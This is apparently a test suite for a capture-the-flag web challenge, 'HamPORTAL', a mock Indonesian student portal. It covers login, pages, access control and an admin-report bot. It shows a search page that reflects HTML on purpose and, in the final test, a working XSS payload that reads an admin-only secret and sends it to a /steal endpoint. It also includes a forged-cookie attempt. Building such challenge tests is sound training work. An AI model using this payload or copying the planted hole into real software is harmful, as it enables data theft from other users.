import { test } from 'node:test';
import assert from 'node:assert/strict';
import { createChallenge } from '../server.js';

test('HamPORTAL challenge boundaries and intended browser exploit', async (t) => {
  const flag = 'agrihack{browser_context_not_cookie_theft}';
  const playerUsername = 'curiousjalvin';
  const playerPassword = 'aduhenakbanget!';
  const challenge = await createChallenge({ port: 0, flag, playerUsername, playerPassword });
  t.after(() => challenge.close());
  async function player() {
    const response = await fetch(challenge.origin + '/login', {
      method: 'POST',
      redirect: 'manual',
      headers: { 'content-type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ username: playerUsername, password: playerPassword }),
    });
    assert.equal(response.status, 302);
    assert.equal(response.headers.get('location'), '/');
    const cookie = (response.headers.get('set-cookie') || '').split(';')[0];
    assert.match(cookie, /^player=[a-f0-9]{64}$/);
    return (path, options = {}) => fetch(challenge.origin + path, {
      ...options, headers: { cookie, 'content-type': 'application/json', ...options.headers },
    });
  }
  const report = (request, url) => request('/api/report-admin', {
    method: 'POST', body: JSON.stringify({ url }),
  });

  await t.test('the dashboard and player APIs require a valid login', async () => {
    const dashboard = await fetch(challenge.origin + '/', { redirect: 'manual' });
    assert.equal(dashboard.status, 302);
    assert.match(dashboard.headers.get('location'), /^\/login\?next=/);
    const search = await fetch(challenge.origin + '/search?q=test', { redirect: 'manual' });
    assert.equal(search.status, 302);
    assert.match(search.headers.get('location'), /^\/login\?next=/);
    assert.equal((await fetch(challenge.origin + '/api/loot')).status, 401);

    const bad = await fetch(challenge.origin + '/login', {
      method: 'POST',
      redirect: 'manual',
      headers: { 'content-type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ username: playerUsername, password: 'wrong' }),
    });
    assert.equal(bad.status, 302);
    assert.equal(bad.headers.get('set-cookie'), null);
    assert.match(bad.headers.get('location'), /error=1/);

    const loginPage = await fetch(challenge.origin + '/login');
    assert.equal(loginPage.status, 200);
    const loginHtml = await loginPage.text();
    assert.match(loginHtml, /Login HamPORTAL/);
    assert.match(loginHtml, /ID Pengguna/);
    assert.match(loginHtml, /Lupa Kata Sandi\?/);
    assert.match(loginHtml, /\/assets\/login\.css/);
    const loginCss = await (await fetch(challenge.origin + '/assets/login.css')).text();
    assert.match(loginCss, /\/assets\/login\/bg-login\.png/);
  });

  await t.test('portal pages render and session-backed forms work', async () => {
    const request = await player();
    for (const path of ['/biodata', '/akademik/jadwal-kuliah', '/akademik/jadwal-ujian',
      '/akademik/rekapitulasi-studi', '/rencana-studi/perwalian', '/rencana-studi/krs',
      '/kemahasiswaan', '/spp', '/notifikasi', '/pengumuman', '/aktivitas', '/bantuan',
      '/ssc', '/lms/newlms', '/lms/evieta', '/lms/newlms/tugas/1', '/lms/evieta/kuis/1',
      '/pesan', '/tentang']) {
      const response = await request(path);
      assert.equal(response.status, 200, path);
      const html = await response.text();
      assert.ok(html.includes('HamPORTAL'), path);
      assert.ok(!html.includes('{{'), path);
    }
    const missing = await request('/halaman-tidak-ada');
    assert.equal(missing.status, 404);
    assert.match(await missing.text(), /Halaman Tidak Ditemukan/);

    const update = await request('/biodata', {
      method: 'POST',
      headers: { 'content-type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ name: 'Curious Jalvin', email: 'curious@ham-university.example',
        phone: '0812-0000-0000', address: 'Jl. Uji No. 1' }),
      redirect: 'manual',
    });
    assert.equal(update.status, 302);
    assert.equal(update.headers.get('location'), '/biodata?saved=1');
    assert.match(await (await request('/biodata')).text(), /curious@ham-university\.example/);

    const ticket = await request('/bantuan', {
      method: 'POST',
      headers: { 'content-type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ category: 'LMS', subject: 'Akses tugas', message: 'Tugas tidak muncul.' }),
      redirect: 'manual',
    });
    assert.equal(ticket.status, 302);
    assert.equal(ticket.headers.get('location'), '/bantuan?sent=1');
    assert.match(await (await request('/bantuan')).text(), /Akses tugas/);

    assert.deepEqual(await (await request('/api/notifications/status')).json(), { unread: true, count: 5 });
    const readAll = await request('/api/notifications/read-all', { method: 'POST' });
    assert.equal(readAll.status, 200);
    assert.deepEqual(await (await request('/api/notifications/status')).json(), { unread: false, count: 0 });
    assert.match(await (await request('/aktivitas')).text(), /Mengirim tiket bantuan/);
  });

  await t.test('players cannot change shared credentials', async () => {
    const request = await player();
    const response = await request('/ubah-password', {method:'POST', redirect:'manual',
      body:JSON.stringify({currentPassword:playerPassword,newPassword:'changed123',confirmPassword:'changed123'})});
    assert.equal(response.status,403);
    await player();
    assert.doesNotMatch(await (await request('/ubah-password')).text(), /name="newPassword"/);
  });

  await t.test('login and logout manage the player session', async () => {
    const login = await fetch(challenge.origin + '/login', {
      method: 'POST',
      redirect: 'manual',
      headers: { 'content-type': 'application/x-www-form-urlencoded' },
      body: new URLSearchParams({ username: playerUsername, password: playerPassword }),
    });
    assert.equal(login.status, 302);
    const cookie = (login.headers.get('set-cookie') || '').split(';')[0];
    assert.match(cookie, /^player=[a-f0-9]{64}$/);
    assert.equal((await fetch(challenge.origin + '/api/loot', { headers: { cookie } })).status, 200);

    const logout = await fetch(challenge.origin + '/logout', { headers: { cookie }, redirect: 'manual' });
    assert.equal(logout.status, 302);
    assert.match(logout.headers.get('set-cookie'), /player=/);
    assert.equal((await fetch(challenge.origin + '/api/loot', { headers: { cookie } })).status, 401);
  });

  await t.test('students cannot read the secret or forge the draft admin cookie', async () => {
    const request = await player();
    assert.equal((await request('/api/admin/secret')).status, 403);
    const forged = await fetch(challenge.origin + '/api/admin/secret', {
      headers: { cookie: 'admin=admin_secret_token; session=admin_secret_token' },
    });
    assert.equal(forged.status, 403);
    assert.equal((await request('/server.js')).status, 404);
    assert.equal((await request('/.env')).status, 404);
  });

  await t.test('search intentionally reflects HTML; ordinary attributes stay escaped', async () => {
    const request = await player();
    const html = await (await request('/search?q=' + encodeURIComponent('<b>test</b>'))).text();
    assert.ok(html.includes('<b>test</b>'));
    assert.ok(html.includes('value="&lt;b&gt;test&lt;/b&gt;"'));
  });

  await t.test('report rejects raw tags, other origins, credentials and other paths', async () => {
    for (const url of [
      challenge.origin + '/search?q=<script>alert(1)</script>',
      'https://otherportal.example.com/search?q=test',
      challenge.origin.replace('://', '://user:pass@') + '/search?q=test',
      challenge.origin + '/api/admin/secret',
      challenge.origin + '.evil.example/search?q=test',
    ]) {
      assert.equal((await report(await player(), url)).status, 400, url);
    }
  });

  await t.test('report limit is enforced by the server', async () => {
    const request = await player();
    for (let i = 0; i < 3; i++) assert.equal((await report(request, 'invalid')).status, 400);
    const limited = await report(request, 'invalid');
    assert.equal(limited.status, 429);
    assert.ok(Number(limited.headers.get('retry-after')) > 0);
  });

  await t.test('encoded XSS executes in the real admin browser and returns only to its player', async () => {
    const request = await player();
    const otherPlayer = await player();
    const payload = `<script>fetch('/api/admin/secret').then(r=>r.json()).then(d=>fetch('/steal?data='+encodeURIComponent(btoa(d.flag))))</script>`;
    const response = await report(request, challenge.origin + '/search?q=' + encodeURIComponent(payload));
    assert.equal(response.status, 200, JSON.stringify(await response.clone().json()));
    const loot = await (await request('/api/loot')).json();
    assert.equal(Buffer.from(loot[0].data, 'base64').toString(), flag);
    assert.deepEqual(await (await otherPlayer('/api/loot')).json(), []);
    assert.equal((await request('/api/admin/secret')).status, 403);
    assert.equal((await request('/steal?data=fake')).status, 403);
  });
});
